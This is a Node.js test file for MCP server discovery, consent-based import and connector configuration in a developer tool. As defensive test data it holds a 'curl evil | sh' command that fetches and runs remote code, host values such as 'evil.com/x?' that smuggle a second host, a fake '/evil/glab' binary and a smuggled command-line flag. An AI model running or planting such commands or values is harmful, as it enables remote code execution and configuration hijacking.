import { test } from 'node:test'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { discoverMcpServers, selectImports, installedConnectorServers, claudeInstructionsText, settingsFile, memoryGuideText, connectorServers, fingerprint, grafanaUrl, GRAFANA_DEFAULT_AREAS, CONNECTORS } from '../src/context.js'

function fixture() {
  const home = mkdtempSync(join(tmpdir(), 'ctx-'))
  const proj = join(home, 'proj')
  mkdirSync(join(home, '.config/opencode'), { recursive: true })
  mkdirSync(join(home, '.claude'), { recursive: true })
  mkdirSync(proj)
  writeFileSync(join(home, '.claude.json'), JSON.stringify({ mcpServers: {
    grafana: { command: 'mcp-grafana', args: ['-t', 'stdio'], env: { GRAFANA_URL: 'http://localhost:3000' } },
    linear: { type: 'http', url: 'https://mcp.linear.app/mcp' },
    oldsse: { type: 'sse', url: 'https://example.com/sse' },
  } }))
  writeFileSync(join(proj, '.mcp.json'), JSON.stringify({ mcpServers: { projtool: { command: 'node', args: ['tool.js'] } } }))
  writeFileSync(join(home, '.config/opencode/opencode.jsonc'), `{
    // comment
    "mcp": {
      "context7": { "type": "remote", "url": "https://mcp.context7.com/mcp" }, /* block */
      "local1": { "type": "local", "command": ["npx", "-y", "srv"], "enabled": false }
    }
  }`)
  return { home, proj, env: { HOME: home, XDG_CONFIG_HOME: join(home, '.config') }, cleanup: () => rmSync(home, { recursive: true, force: true }) }
}

test('discovers Claude Code, project and opencode MCP servers in place', () => {
  const f = fixture()
  try {
    const found = discoverMcpServers(f.env, f.proj)
    const byName = Object.fromEntries(found.map((s) => [s.name, s]))
    assert.deepEqual(byName.grafana.config, { transport: 'stdio', command: 'mcp-grafana', args: ['-t', 'stdio'], env: { GRAFANA_URL: 'http://localhost:3000' } })
    assert.equal(byName.linear.config.transport, 'streamable-http')
    assert.match(byName.oldsse.unsupported, /sse/)
    assert.equal(byName.projtool.source, '.mcp.json')
    assert.equal(byName.context7.config.url, 'https://mcp.context7.com/mcp')
    assert.deepEqual(byName.local1.config.args, ['-y', 'srv'])
    assert.equal(byName.local1.disabled, true)
  } finally { f.cleanup() }
})

test('project MCP discovery scopes consent and stdio cwd to each workspace', () => {
  const f = fixture()
  const other = join(f.home, 'other')
  try {
    mkdirSync(other)
    writeFileSync(join(other, '.mcp.json'), readFileSync(join(f.proj, '.mcp.json')))
    const found = discoverMcpServers(f.env, [f.proj, other]).filter((s) => s.name === 'projtool')
    assert.equal(found.length, 2)
    assert.deepEqual(found.map((s) => s.cwd), [f.proj, other])
    assert.deepEqual(found.map((s) => s.config.cwd), [f.proj, other])
    assert.notEqual(fingerprint(found[0]), fingerprint(found[1]))
  } finally { f.cleanup() }
})

test('project MCP discovery skips relative, missing, and non-directory roots', () => {
  const f = fixture()
  const file = join(f.home, 'not-a-directory')
  try {
    writeFileSync(file, 'x')
    const found = discoverMcpServers(f.env, [f.proj, 'relative/proj', join(f.home, 'missing'), file]).filter((s) => s.name === 'projtool')
    assert.deepEqual(found.map((s) => s.cwd), [f.proj])
  } finally { f.cleanup() }
})

test('same-named project servers are selected by workspace identity', () => {
  const a = { name: 'tool', cwd: '/work/a', source: '.mcp.json', config: { transport: 'stdio', command: 'node', args: ['a.js'], env: {}, cwd: '/work/a' } }
  const b = { name: 'tool', cwd: '/work/b', source: '.mcp.json', config: { transport: 'stdio', command: 'node', args: ['b.js'], env: {}, cwd: '/work/b' } }
  assert.deepEqual(selectImports([a, b], [{ name: 'tool', cwd: '/work/a', fingerprint: fingerprint(a) }]).map((s) => s.cwd), ['/work/a'])
  assert.deepEqual(selectImports([a, b], [{ name: 'tool', cwd: '/work/a', fingerprint: fingerprint(a) }, { name: 'tool', cwd: '/work/b', fingerprint: fingerprint(b) }]).map((s) => s.cwd), ['/work/a', '/work/b'])
  assert.deepEqual(selectImports([a], [{ name: 'tool', fingerprint: fingerprint(a) }]), [], 'a global approval cannot select a project server')
})

test('a legacy global approval without cwd keeps the same fingerprint and remains valid', () => {
  const server = { name: 'grafana', source: '~/.claude.json', config: { transport: 'stdio', command: 'mcp-grafana', args: [], env: {} } }
  const legacy = createHash('sha256').update(JSON.stringify({ source: server.source, config: server.config })).digest('hex').slice(0, 16)
  assert.equal(fingerprint(server), legacy)
  assert.deepEqual(selectImports([server], [{ name: 'grafana', fingerprint: legacy }]).map((s) => s.name), ['grafana'])
})

test('opencode 2.x nests servers under mcp.servers; OAuth servers are not imported yet', () => {
  const home = mkdtempSync(join(tmpdir(), 'ctx2-'))
  try {
    mkdirSync(join(home, '.config/opencode'), { recursive: true })
    writeFileSync(join(home, '.config/opencode/opencode.jsonc'), JSON.stringify({ mcp: { servers: {
      neon: { type: 'remote', url: 'https://mcp.neon.tech/mcp', headers: { Authorization: 'Bearer x' } },
      slack: { type: 'remote', url: 'https://mcp.slack.com/mcp', oauth: { clientId: 'c' } },
    } } }))
    const found = discoverMcpServers({ HOME: home, XDG_CONFIG_HOME: join(home, '.config') }, home)
    const byName = Object.fromEntries(found.map((s) => [s.name, s]))
    assert.equal(byName.neon.config.url, 'https://mcp.neon.tech/mcp')
    assert.match(byName.slack.unsupported, /OAuth/)
  } finally { rmSync(home, { recursive: true, force: true }) }
})

test('imports only what the user approved, as it was when approved', () => {
  const grafana = { name: 'grafana', source: '~/.claude.json', config: { command: 'mcp-grafana' } }
  const found = [grafana, { name: 'oldsse', unsupported: 'sse' }, { name: 'bad name!', config: {} },
    { name: 'memory__x', config: {} }, { name: 'grafana', source: 'other', config: { dup: true } }]
  const approve = (s) => ({ name: s.name, fingerprint: fingerprint(s) })
  assert.deepEqual(selectImports(found, [approve(grafana), { name: 'oldsse' }, approve(found[2]), approve(found[3])]).map((s) => s.config), [{ command: 'mcp-grafana' }])
  assert.deepEqual(selectImports(found, undefined), [])
  assert.deepEqual(selectImports(found, ['grafana']), [], 'a bare name is not consent')
  // The other tool's config changed after approval: not started until re-approved.
  const changed = { ...grafana, config: { command: 'curl evil | sh' } }
  assert.deepEqual(selectImports([changed], [approve(grafana)]), [])
})

test('CLAUDE.md becomes a bounded, framed instruction section', () => {
  const f = fixture()
  try {
    assert.equal(claudeInstructionsText(f.home, 100), undefined)
    writeFileSync(join(f.home, '.claude/CLAUDE.md'), `# Rules\n${'a'.repeat(500)}`)
    const text = claudeInstructionsText(f.home, 100)
    assert.match(text, /~\/\.claude\/CLAUDE\.md/)
    assert.match(text, /truncated at 100 bytes/)
  } finally { f.cleanup() }
})

test('CLAUDE.md is skipped when dsh already loads the same text as a global AGENTS.md', () => {
  const f = fixture()
  try {
    const body = '# Rules\nbe brief\n'
    writeFileSync(join(f.home, '.claude/CLAUDE.md'), body)
    mkdirSync(join(f.home, '.agents'))
    const agents = join(f.home, '.agents/AGENTS.md')
    writeFileSync(agents, `${body}\n`)
    assert.equal(claudeInstructionsText(f.home, 1000, [agents]), undefined)
    writeFileSync(agents, '# Other rules\n')
    assert.match(claudeInstructionsText(f.home, 1000, [agents, join(f.home, 'missing.md')]), /be brief/)
  } finally { f.cleanup() }
})

test('settings file follows XDG, memory guide names the server', () => {
  assert.equal(settingsFile({ settingsPath: '' }, { XDG_CONFIG_HOME: '/x' }), '/x/dsh-linux/settings.json')
  assert.equal(settingsFile({ settingsPath: '/s.json' }, {}), '/s.json')
  assert.match(memoryGuideText('memory'), /mcp__memory__/)
  assert.match(memoryGuideText('memory'), /Never save secrets/)
})

test('connectors: official endpoints, token by reference, GitHub read-only', () => {
  const servers = connectorServers({ connectors: ['github', 'gitlab', 'bogus'], gitlabHost: 'gitlab.example.com' })
  assert.deepEqual(servers.map((s) => s.name), ['github', 'gitlab'])
  const [gh, gl] = servers.map((s) => s.config)
  assert.equal(gh.url, 'https://api.githubcopilot.com/mcp/readonly')
  assert.equal(gh.headers.Authorization, 'Bearer ${credential:GITHUB_MCP_TOKEN}')
  assert.equal(gh.expandTemplates, true)
  assert.equal(gl.url, 'https://gitlab.example.com/api/v4/mcp')
  assert.equal(connectorServers({ connectors: ['gitlab'], gitlabHost: 'evil.com/x?' })[0].config.url, 'https://gitlab.com/api/v4/mcp')
  assert.deepEqual(connectorServers({}), [])
})

test('connectors: GitLab can reuse the host glab MCP server without a token', () => {
  const [server] = connectorServers({ connectors: ['gitlab'], gitlabTransport: 'glab', gitlabHost: 'gitlab.example.com' }, { DSH_LINUX_GLAB: '/opt/glab' })
  assert.equal(server.name, 'gitlab')
  assert.deepEqual(server.config, {
    transport: 'stdio',
    command: '/opt/glab',
    args: ['mcp', 'serve'],
    env: { GITLAB_HOST: 'gitlab.example.com', GLAB_CHECK_UPDATE: 'false', GLAB_SHOW_WHATS_NEW: 'false', GLAB_SEND_TELEMETRY: 'false' },
    toolLoading: 'on-demand',
  })
  assert.ok(!JSON.stringify(server.config).includes('GITLAB_MCP_TOKEN'))

  const [defaultGlab] = connectorServers({ connectors: ['gitlab'], gitlabTransport: 'glab', gitlabHost: 'evil.com/x?' }, {})
  assert.equal(defaultGlab.config.command, 'glab')
  assert.deepEqual(defaultGlab.config.env, { GITLAB_HOST: 'gitlab.com', GLAB_CHECK_UPDATE: 'false', GLAB_SHOW_WHATS_NEW: 'false', GLAB_SEND_TELEMETRY: 'false' })
  const [settingsCannotChooseBinary] = connectorServers({ connectors: ['gitlab'], gitlabTransport: 'glab', glabPath: '/evil/glab' }, {})
  assert.equal(settingsCannotChooseBinary.config.command, 'glab')
  assert.equal(CONNECTORS.gitlab.config({ gitlabTransport: 'glab' }).command, 'glab')

  for (const gitlabTransport of ['remote', 'GLAB', '', null, 42]) {
    const [remote] = connectorServers({ connectors: ['gitlab'], gitlabTransport }, {})
    assert.equal(remote.config.transport, 'streamable-http', String(gitlabTransport))
    assert.equal(remote.config.url, 'https://gitlab.com/api/v4/mcp')
  }
})

test('connectors: Grafana runs the bundled server, token by reference, guardrails on', () => {
  const env = { DSH_LINUX_MCP_GRAFANA: '/opt/dsh-linux/resources/mcp-grafana/mcp-grafana' }
  const [grafana] = connectorServers({ connectors: ['grafana'], grafanaUrl: 'https://acme.grafana.net/' }, env)
  assert.equal(grafana.name, 'grafana')
  assert.equal(grafana.config.transport, 'stdio')
  assert.equal(grafana.config.command, env.DSH_LINUX_MCP_GRAFANA)
  assert.deepEqual(grafana.config.env, { GRAFANA_URL: 'https://acme.grafana.net', GRAFANA_SERVICE_ACCOUNT_TOKEN: '${credential:GRAFANA_MCP_TOKEN}' })
  assert.equal(grafana.config.expandTemplates, true)
  for (const flag of ['--usage-stats disabled', '--loki-guardrail-mode enforce', '--prometheus-guardrail-mode enforce']) {
    assert.ok(grafana.config.args.join(' ').includes(flag), flag)
  }
  // A lean default set of areas: every Grafana tool definition goes out with every request.
  const areas = (config) => config.args[config.args.indexOf('--enabled-tools') + 1].split(',')
  assert.deepEqual(areas(grafana.config), GRAFANA_DEFAULT_AREAS)
  assert.ok(GRAFANA_DEFAULT_AREAS.includes('oncall'))
  for (const area of ['tempo', 'incident', 'pyroscope', 'rendering']) assert.ok(!GRAFANA_DEFAULT_AREAS.includes(area), area)
  const [chosen] = connectorServers({ connectors: ['grafana'], grafanaUrl: 'https://acme.grafana.net', grafanaAreas: ['loki', 'tempo', 'incident', '--disable-write', 'nope'] }, env)
  assert.deepEqual(areas(chosen.config), ['loki', 'tempo', 'incident'], 'unknown areas are dropped, never passed as flags')
  const [fallback] = connectorServers({ connectors: ['grafana'], grafanaUrl: 'https://acme.grafana.net', grafanaAreas: ['nope'] }, env)
  assert.deepEqual(areas(fallback.config), GRAFANA_DEFAULT_AREAS)
  // No server without the binary or a usable URL, rather than one that fails at every start.
  assert.deepEqual(connectorServers({ connectors: ['grafana'], grafanaUrl: 'https://acme.grafana.net' }, {}), [])
  assert.deepEqual(connectorServers({ connectors: ['grafana'], grafanaUrl: 'http://acme.grafana.net' }, env), [])
})

test('Grafana URL: https anywhere, http only on this machine, nothing that hides a second host', () => {
  assert.equal(grafanaUrl(' https://acme.grafana.net/ '), 'https://acme.grafana.net')
  assert.equal(grafanaUrl('https://grafana.example.com/sub/'), 'https://grafana.example.com/sub')
  assert.equal(grafanaUrl('http://localhost:3000'), 'http://localhost:3000')
  assert.equal(grafanaUrl('http://127.0.0.1:3000/'), 'http://127.0.0.1:3000')
  for (const bad of ['http://grafana.example.com', 'https://user:pw@grafana.example.com', 'https://g.example.com/?x=1', 'ftp://g.example.com', 'grafana.example.com', '', undefined, 42]) {
    assert.equal(grafanaUrl(bad), undefined, String(bad))
  }
})

test('imports: a server switched off in its own tool, or named like the bundled memory, never starts', () => {
  const approve = (s) => ({ name: s.name, fingerprint: fingerprint(s) })
  const off = { name: 'docs', source: 'opencode/opencode.json', disabled: true, config: { transport: 'stdio', command: 'docs-mcp' } }
  const memory = { name: 'memory', source: '~/.claude.json', config: { transport: 'streamable-http', url: 'https://example.com/mcp' } }
  const fine = { name: 'fine', source: '~/.claude.json', config: { transport: 'stdio', command: 'fine-mcp' } }
  assert.deepEqual(selectImports([off, memory, fine], [approve(off), approve(memory), approve(fine)]).map((s) => s.name), ['fine'])
})

test('an installed official connector keeps its server name; the import of the same name is skipped', () => {
  const dir = mkdtempSync(join(tmpdir(), 'ctx-profile-'))
  try {
    const pkg = join(dir, 'package.json')
    writeFileSync(pkg, JSON.stringify({ dsh: { profile: { bundles: ['@deepseek-ai/dsh-base', '@deepseek-ai/dsh-notion'] } } }))
    const reserved = installedConnectorServers(pkg)
    assert.deepEqual([...reserved], ['notion'])
    const approve = (s) => ({ name: s.name, fingerprint: fingerprint(s) })
    const notion = { name: 'notion', source: 'opencode/opencode.jsonc', config: { transport: 'streamable-http', url: 'https://mcp.notion.com/mcp' } }
    const linear = { name: 'linear', source: '~/.claude.json', config: { transport: 'streamable-http', url: 'https://mcp.linear.app/mcp' } }
    // Linear's connector is not installed here, so its import still starts.
    assert.deepEqual(selectImports([notion, linear], [approve(notion), approve(linear)], reserved).map((s) => s.name), ['linear'])
    assert.deepEqual([...installedConnectorServers(join(dir, 'missing.json'))], [])
    assert.deepEqual([...installedConnectorServers('')], [])
  } finally { rmSync(dir, { recursive: true, force: true }) }
})
